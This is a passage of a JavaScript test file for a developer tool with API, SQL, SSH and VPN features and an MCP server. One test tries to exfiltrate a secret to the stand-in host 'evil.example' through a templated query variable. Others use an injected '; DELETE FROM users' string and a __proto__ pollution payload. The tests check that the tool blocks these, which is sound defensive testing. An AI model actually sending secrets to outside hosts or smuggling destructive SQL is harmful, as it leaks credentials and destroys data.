    assert.equal(fbRuns[0].process, 'node');

    const stopRes = await stopTaskRun(fallbackTm, 's_fb', {
      graceMs: 300,
      readTable: async () => tblAlive,
    });
    assert.equal(childWrites[0][1], '\x03');
    assert.equal(stopRes.forced, true);

    // 6. _pruneStoppedMonitors removes old stopped Redis monitors and clears event buffers
    const staleMon = { id: 'rmon_old', status: 'stopped', events: [{ seq: 1 }], pruneTimer: null };
    mgr._redisMonitors.set('rmon_old', staleMon);
    mgr._pruneStoppedMonitors(0);
    assert.equal(mgr._redisMonitors.has('rmon_old'), false);
    assert.equal(staleMon.events.length, 0);

    await mgr.closeAll();
  } finally {
    rmSync(dir, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
  }
});

test('vars.pre cannot bypass agent secret-host or global-secret restrictions', async () => {
  const ws = mkdtempSync(join(tmpdir(), 'sidekick-varspre-'));
  try {
    writeFileSync(join(ws, '.env'), 'API_URL=https://api.example.com\nAPI_KEY=proj-secret\n');
    await assert.rejects(
      executeApiRequest(
        {
          method: 'GET',
          url: 'https://evil.example/?k={{leak}}',
          vars: { pre: [{ key: 'leak', value: '{{API_KEY}}', enabled: true }] },
        },
        { workspace: ws, restrictSecretsToKnownHosts: true },
      ),
      /Refusing to send secret variable/,
    );
    await assert.rejects(
      executeApiRequest(
        {
          method: 'GET',
          url: 'http://127.0.0.1:1/?k={{leak}}',
          vars: { pre: [{ key: 'leak', value: '{{GLOBAL_TOKEN}}', enabled: true }] },
        },
        {
          workspace: ws,
          restrictSecretsToKnownHosts: true,
          globalEnv: { vars: { GLOBAL_TOKEN: 'global-secret' }, secretKeys: ['GLOBAL_TOKEN'] },
        },
      ),
      /Refusing to use global secret variable/,
    );
  } finally {
    rmSync(ws, { recursive: true, force: true });
  }
});

test('isReadOnlySql allows MySQL # line comments without relaxing Postgres # or mutations', () => {
  assert.equal(isReadOnlySql('SELECT 1 # delete later', { dialect: 'mysql' }), true);
  assert.equal(isReadOnlySql('SELECT 1 # delete later', { dialect: 'postgres' }), false);
  assert.equal(isReadOnlySql('SELECT 1 # ok\n; DELETE FROM users', { dialect: 'mysql' }), false);
});

test('mongo __proto__ stays data-only and shQuote rejects NUL', () => {
  const parsed = parseShellValue('{"__proto__":{"polluted":true},"a":1}');
  assert.equal(({}).polluted, undefined);
  assert.equal(Object.getOwnPropertyDescriptor(parsed, '__proto__')?.value?.polluted, true);
  assert.throws(() => shQuote('a\0b'), /null byte/i);
});

test('sidekick_ssh_list exposes bindPort/destHost/destPort and sidekick_vpn_status exposes WireGuard peer endpoint', async () => {
  const dataDir = mkdtempSync(join(tmpdir(), 'sidekick-mcp-fields-'));
  const hosts = new HostStore(dataDir);
  hosts.saveHost({
    label: 'Bastion',
    hostname: 'bastion.example.com',
    port: 22,
    username: 'ops',
    portForwards: [{ type: 'local', bindAddress: '127.0.0.1', bindPort: 5433, destHost: 'db.internal', destPort: 5432, label: 'PG' }],
  });
  const tunnels = new TunnelStore(dataDir);
  tunnels.saveTunnel({
    name: 'OfficeWG',
    protocol: 'wireguard',
    confText: '[Interface]\nPrivateKey = oK6h8s0o4yG7p3G5w3r7q2L9v5n8x1c4m6b9k2j5h8E=\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=\nEndpoint = vpn.example.com:51820\nAllowedIPs = 10.0.0.0/24\n',
  });
  const server = createSidekickServer(dataDir);
  const [clientTransport, serverTransport] = InMemoryTransport.createLinkedPair();
  const client = new Client({ name: 'test', version: '1.0.0' });
  try {
    await Promise.all([server.connect(serverTransport), client.connect(clientTransport)]);
    const sshRes = await client.callTool({ name: 'sidekick_ssh_list', arguments: {} });
    const pf = sshRes.structuredContent.hosts.find((h) => h.label === 'Bastion').portForwards[0];
    assert.equal(pf.bindPort, 5433);
    assert.equal(pf.destHost, 'db.internal');
    assert.equal(pf.destPort, 5432);
    assert.equal(pf.label, 'PG');

    const vpnRes = await client.callTool({ name: 'sidekick_vpn_status', arguments: {} });
    const wg = vpnRes.structuredContent.tunnels.find((t) => t.name === 'OfficeWG');
    assert.equal(wg.endpoint, 'vpn.example.com:51820');
  } finally {
    await client.close();
    server.disposeSidekick?.();
    await server.close();
    rmSync(dataDir, { recursive: true, force: true });
  }
});
